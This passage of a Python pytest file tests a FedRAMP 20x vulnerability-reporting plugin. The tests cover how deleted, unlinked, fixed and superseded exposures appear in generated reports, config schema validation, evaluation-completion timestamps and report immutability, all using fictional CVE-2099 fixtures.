            name: tracking_id({k: str(getattr(vdr.VdrExposure.objects.get(entity=x), k) or "") for k in (
                "finding_source", "finding_source_key", "component_ref", "owner_kind", "owner_ref", "container_ref")})
            for name, x in (("deleted", x_deleted), ("unlinked", x_unlinked), ("open", x_open), ("fixed", x_fixed))
        }  # fmt: skip
        # What the exposure collector does when a finding is deleted, loses its vulnerability, or is fixed.
        assert delete_node(deleted.pk).success
        [link] = Edge.objects.filter(
            from_entity_id=unlinked.pk, edge_type="CONCERNS_COMPLIANCE_VULNERABILITY__compliance_core"
        )
        assert delete_edge_by_entity(link.entity_id).success
        _set_status(fixed, "resolved")
        for x in (x_deleted, x_unlinked, x_fixed):
            _set_status(x, "closed")
        _ready_self_test(monkeypatch)
        job = _run(seeded, _configure())
        assert (job.status, job.conclusion) == ("complete", "complete"), job.report
        reports = _reports(job)
        for kind in ("vdt", "avi", "mrh"):
            body = json.dumps(_body(reports[kind]))
            assert ids["deleted"] not in body and ids["unlinked"] not in body
        # The open one and the fixed one are the only records, and only the fixed one is Remediated.
        active = _body(reports["mrh"])["activeVulnerabilities"]
        assert {d["providerTrackingId"]: d.get("finalDisposition") for d in active} == {
            ids["fixed"]: "Remediated", ids["open"]: None,
        }  # fmt: skip
        assert reports["mrh"].record_count == 2
        assert (
            "2 record(s) left out, the finding gone with no fix (finding_deleted 1, finding_unlinked 1)"
            in json.dumps(job.report)
        )


@pytest.mark.spec("req-fedramp-20x-vdr-deadlines-9")
def test_the_configuration_takes_the_class_in_either_case() -> None:
    """Q209c: a class saved as `C` is valid under the same schema version and read as `c`."""
    import jsonschema
    from tap_plugin.fedramp_20x_vdr.actions.vdr_report import action as module

    settings = {"fedramp_id": "FR1", "certification_package_overview_uri": "https://example.com/p", "fedramp_class": "C",
                "scheme": "algo", "reporting_start": "2026-01-01T00:00:00Z", "consolidate_host_groups": []}  # fmt: skip
    jsonschema.validate(settings, module.CONFIG_SCHEMA)
    assert module._settings(settings)["fedramp_class"] == "c"  # noqa: SLF001
    # Version 2 is `consolidate_host_groups` (req-fedramp-20x-vdr-grouping); the class in either case raised none.
    assert module.VdrReportAction.CONFIG_SCHEMA_VERSION == 2
    with pytest.raises(jsonschema.ValidationError):
        jsonschema.validate({**settings, "fedramp_class": "E"}, module.CONFIG_SCHEMA)


class TestEvaluationCompletedAt:
    """Q201e: complete once the method backs PAIN and a reachability and an exploitability record cover the exposure;
    completed at the latest of the evaluation's `evaluated_at` and the deciding records' `analyzed_at`."""

    @staticmethod
    def _facts(x: Entity) -> Any:
        from datetime import UTC, datetime

        from tap_plugin.fedramp_20x_vdr.report.grid import exposure_facts

        row = vdr.VdrExposure.objects.get(entity=x)
        [found] = [f for f in exposure_facts("algo", datetime.now(UTC), db_alias="default") if f.key["finding_source_key"] == row.finding_source_key]
        return found

    @staticmethod
    def _exposure(key: str) -> Entity:
        f = finding(key, first_detected_at="2026-11-01T00:00:00+00:00")
        _vuln(f, f"CVE-2099-{key}")
        return exposure(f)

    @pytest.mark.spec("req-fedramp-20x-vdr-mapping-17")
    @pytest.mark.spec("req-fedramp-20x-vdr-deadlines-6")
    @pytest.mark.parametrize(
        ("evaluated_at", "reach_at", "exploit_at", "latest"),
        [
            ("2026-11-29T09:00:00+00:00", "2026-11-02T00:00:00+00:00", "2026-11-03T00:00:00+00:00", "2026-11-29T09:00:00+00:00"),
            ("2026-11-29T09:00:00+00:00", "2026-12-01T00:00:00+00:00", "2026-11-03T00:00:00+00:00", "2026-12-01T00:00:00+00:00"),
            ("2026-11-29T09:00:00+00:00", "2026-11-02T00:00:00+00:00", "2026-12-02T00:00:00+00:00", "2026-12-02T00:00:00+00:00"),
        ],
    )
    def test_it_is_the_latest_of_the_three_times(self, evaluated_at: str, reach_at: str, exploit_at: str, latest: str) -> None:
        from datetime import datetime

        x = self._exposure("0101")
        back_with_input(evaluation(x, "algo", pain="N3", evaluator="algo", evaluated_at=evaluated_at), "pain")
        reachability(x, False, analyzed_at=reach_at)
        exploitability(x, True, analyzed_at=exploit_at)
        facts = self._facts(x)
        assert (facts.pain, facts.internet_reachable, facts.likely_exploitable) == ("N3", False, True)
        assert facts.evaluated_at == datetime.fromisoformat(latest)

    @pytest.mark.spec("req-fedramp-20x-vdr-mapping-17")
    @pytest.mark.spec("req-fedramp-20x-vdr-deadlines-6")
    @pytest.mark.parametrize("missing", ["pain", "reachability", "exploitability", "evaluation"])
    def test_it_is_absent_when_any_one_is_missing(self, missing: str) -> None:
        from datetime import UTC, datetime, timedelta

        from tap_plugin.fedramp_20x_vdr.report.grid import timeframes
        from tap_plugin.fedramp_20x_vdr.report.records import build_documents

        x = self._exposure("0102")
        if missing != "evaluation":
            e = evaluation(x, "algo", pain="N3", **EVALUATED)
            if missing != "pain":
                back_with_input(e, "pain")
        if missing != "reachability":
            reachability(x, False)
        if missing != "exploitability":
            exploitability(x, True)
        facts = self._facts(x)
        assert facts.evaluated_at is None
        now = datetime.now(UTC)
        docs = build_documents(
            [facts], uri="https://example.com/cpo", periods={"vdt": (now - timedelta(days=30), now), "avi": (now - timedelta(days=30), now)},
            generated_at=now, tf=timeframes("b", db_alias="default"), scheme="algo",
        )  # fmt: skip
        [record] = docs.vdt["vulnerabilities"]
        assert "evaluationCompletedAt" not in record
        text = record["supplementaryRiskInformation"]
        assert ("Internet reachability not analyzed" in text) is (missing == "reachability")
        assert ("Likely exploitability not analyzed" in text) is (missing == "exploitability")

    @pytest.mark.spec("req-fedramp-20x-vdr-reachability-5")
    @pytest.mark.spec("req-fedramp-20x-vdr-exploitability-3")
    def test_the_flags_are_the_records_whether_or_not_the_scheme_evaluated(self) -> None:
        x = self._exposure("0103")  # no evaluation under algo
        reachability(x, False)
        exploitability(x, False)
        facts = self._facts(x)
        assert (facts.evaluated, facts.pain, facts.internet_reachable, facts.likely_exploitable) == (False, None, False, False)


@pytest.mark.spec("req-fedramp-20x-vdr-mapping-15")
def test_nothing_written_after_generated_at_changes_that_instants_facts() -> None:
    """Review of #112, round 4: every kind of record the report reads, written after generated_at or rewritten in a
    field the report cites, leaves the report of that instant exactly as it was. A rewrite of a record that decides a
    factor (an evaluation, an analysis record, an exception) reads as absent instead, the worst case: not asked here."""
    from datetime import UTC, datetime

    from tap_plugin.computing_core.references import runner_ref
    from tap_plugin.fedramp_20x_vdr.report.grid import exposure_facts
    from tap_plugin.fedramp_20x_vdr.report.records import tracking_id
    from tap_plugin.fedramp_20x_vdr.tests.grid import EXPLOITABILITY, REACHABILITY
    from tap_plugin.fedramp_20x_vdr.tests.test_vex import Estate, _kept_exposures

    from tap_grid.services import patch_node

    def facts(at: datetime) -> list[Any]:
        return sorted(exposure_facts("algo", at, db_alias="default"), key=lambda f: tracking_id(f.key))

    def patch(entity: Any, fields: dict[str, Any]) -> None:
        result = patch_node(entity.pk, fields)
        assert result.success, result

    def analysed(kind: str, target: Entity, edge: str, value: bool) -> Entity:
        flag = "reachable" if kind == REACHABILITY else "likely_exploitable"
        made = node(kind, {"analyzer": "a.person", "analyzer_key": f"late-{target.pk}", flag: value,
                           "analysis": {"why": "invented"}, "analyzed_at": "2026-11-01T00:00:00+00:00"})  # fmt: skip
        create_edge(made, target, edge)
        return made

    # Before the instant: a VEX-cited exposure, a rated one with a scanner, an unrated one, and a host running a
    # program, each already carrying an analysis record.
    estate = Estate()
    estate.finding(estate.package(estate.host(("amzn", "2023")), "curl"))
    stream = estate.stream("amzn2023", "curl")
    statement = estate.statement(stream, "not_affected", justification="vulnerable_code_not_present")
    _kept_exposures(estate)
    rated, x_rated = _rated("k1", "CVE-2099-0001", "N3")
    [concerns] = Edge.objects.filter(from_entity_id=rated.pk, edge_type="CONCERNS_COMPLIANCE_VULNERABILITY__compliance_core")
    vuln = Entity.objects.get(pk=concerns.to_entity_id)
    scanner = node("compliance_core__compliance_scanner", {"source": "t", "scanner_key": "scan-1", "name": "Scanner"})
    create_edge(scanner, rated, "DETECTS_COMPLIANCE_FINDING__compliance_core")
    unrated = finding("k2", first_detected_at="2026-11-01T00:00:00+00:00")
    _vuln(unrated, "CVE-2099-0002")
    x_unrated = exposure(unrated)
    host = node("computing_core__host", {"stable_id": "vm-late", "kind": "server"}, dimensions={"tap.computing.host_type": "assert"})
    runs_on = runner_ref("computing_core__host", {"dimension:tap.computing.host_type": "assert", "stable_id": "runner-late"})
    program = node("computing_core__program", {"program_name": "late", "runs_on": runs_on, "path": "/usr/bin/late", "entry": ""})
    analysed(REACHABILITY, host, "ANALYZES_HOST__fedramp_20x_vdr", False)
    analysed(EXPLOITABILITY, program, "ANALYZES_PROGRAM__fedramp_20x_vdr", False)

    instant = datetime.now(UTC)
    before = facts(instant)
    by_finding = {f.key["finding_source_key"]: f for f in before}
    assert (by_finding["k1"].evaluated, by_finding["k1"].pain) == (True, "N3")
    assert (by_finding["k2"].evaluated, by_finding["k2"].pain, by_finding["k2"].internet_reachable) == (False, None, None)
    assert by_finding["k2"].exceptions == ()
    assert len([f for f in before if f.vex]) == 1

    # After the instant, every kind of record the report reads.
    # Evaluations and PAIN: an evaluation dated before the instant, its EVALUATES edge and its method input.
    back_with_input(evaluation(x_unrated, "algo", pain="N1", **EVALUATED), "pain")
    # Analysis records and their edges: exposure-level records, and owner and RUNS_PROGRAM edges that attach the
    # host's and the program's older records.
    reachability(x_unrated, False)
    exploitability(x_unrated, False)
    create_edge(x_unrated, program, "OWNED_BY_PROGRAM__fedramp_20x_vdr")
    create_edge(host, program, "RUNS_PROGRAM__computing_core")
    # A vulnerability, a scanner, a finding and an exception joined to the reported records.
    _vuln(rated, "CVE-2099-0009")
    late_scanner = node("compliance_core__compliance_scanner", {"source": "t", "scanner_key": "scan-2", "name": "Later"})
    create_edge(late_scanner, unrated, "DETECTS_COMPLIANCE_FINDING__compliance_core")
    joined = finding("k1-binary", first_detected_at="2026-01-01T00:00:00+00:00")
    create_edge(x_rated, joined, "EXPOSES_COMPLIANCE_FINDING__fedramp_20x_vdr")
    _except(unrated, "false-positive")
    estate.statement(stream, "fixed", action_statement="ALAS2023-2026-0002")
    # Rewrites of the cited fields of existing records.
    patch(vuln, {"title": "rewritten", "kev": True, "kev_added": "2026-12-01", "kev_due_date": "2026-12-22",
                 "epss_score": 0.97, "epss_date": "2026-12-01", "aliases": ["GHSA-late"]})  # fmt: skip
    patch(rated, {"name": "renamed", "first_detected_at": "2026-02-02T00:00:00+00:00"})
    patch(scanner, {"name": "Renamed"})
    patch(statement, {"justification": "component_not_present", "author": "someone else"})
    patch(x_rated, {"opened_at": "2026-12-01T00:00:00+00:00"})

    assert facts(instant) == before


class TestSupersededRun:
    """Q263a and Q264e: a superseded record is in no document; the run counts it, and says how many the last kept
    historical document still called Remediated. No period is re-issued."""

    @pytest.mark.spec("req-fedramp-20x-vdr-mapping-18")
    @pytest.mark.spec("req-fedramp-20x-vdr-supersession-8")
    def test_the_run_counts_them_and_names_the_earlier_remediated_once(self, seeded: Any, monkeypatch: Any) -> None:
        from tap_plugin.fedramp_20x_vdr.report.records import tracking_id
        from tap_plugin.fedramp_20x_vdr.supersession import SUPERSEDED_EDGE
        from tap_plugin.fedramp_20x_vdr.tests.grid import on_one_host

        f = finding("super-1", first_detected_at="2026-11-01T00:00:00+00:00")
        # Linked to its vulnerability: an open finding with none is `finding_unlinked`, not remediated.
        _vuln(f, "CVE-2099-0128")
        # `old` is made closed and holds no earlier open version, so history cannot judge it: only the edge can.
        old = exposure(f, status="closed", component_ref="binary")
        new = exposure(f, component_ref="source")
        on_one_host("vm-super-1", old, new)  # a successor names what it replaced only on its own runner
        ids = {
            name: tracking_id({k: str(getattr(vdr.VdrExposure.objects.get(entity=x), k) or "") for k in (
                "finding_source", "finding_source_key", "component_ref", "owner_kind", "owner_ref", "container_ref")})
            for name, x in (("old", old), ("new", new))
        }  # fmt: skip
        _ready_self_test(monkeypatch)
        config = _configure()

        # As released: the old exposure is reported Remediated beside the open one, and that document is kept.
        first = _run(seeded, config)
        assert (first.status, first.conclusion) == ("complete", "complete"), first.report
        before = _body(_reports(first)["mrh"])
        assert {d["providerTrackingId"]: d.get("finalDisposition") for d in before["activeVulnerabilities"]} == {
            ids["old"]: "Remediated", ids["new"]: None,
        }  # fmt: skip
        assert "superseded" not in json.dumps(first.report)

        create_edge(old, new, SUPERSEDED_EDGE)
        second = _run(seeded, config)
        assert (second.status, second.conclusion) == ("complete", "complete"), second.report
        reports = _reports(second)
        for kind in ("vdt", "avi", "mrh"):
            assert ids["old"] not in {d["providerTrackingId"] for d in _body(reports[kind]).get("activeVulnerabilities", [])}
        after = _body(reports["mrh"])
        assert [d["providerTrackingId"] for d in after["activeVulnerabilities"]] == [ids["new"]]
        assert ids["old"] in after["activeVulnerabilities"][0]["supplementaryRiskInformation"]
        assert reports["mrh"].record_count == 1
        assert (
            "1 superseded record(s) left out (replaced, not remediated), 1 of them reported Remediated in the last kept "
            "historical document"
        ) in json.dumps(second.report)
        # The first run's file is as issued.
        assert _body(_reports(first)["mrh"]) == before

        third = _run(seeded, config)
        text = json.dumps(third.report)
        assert "1 superseded record(s) left out (replaced, not remediated)" in text and "of them reported" not in text
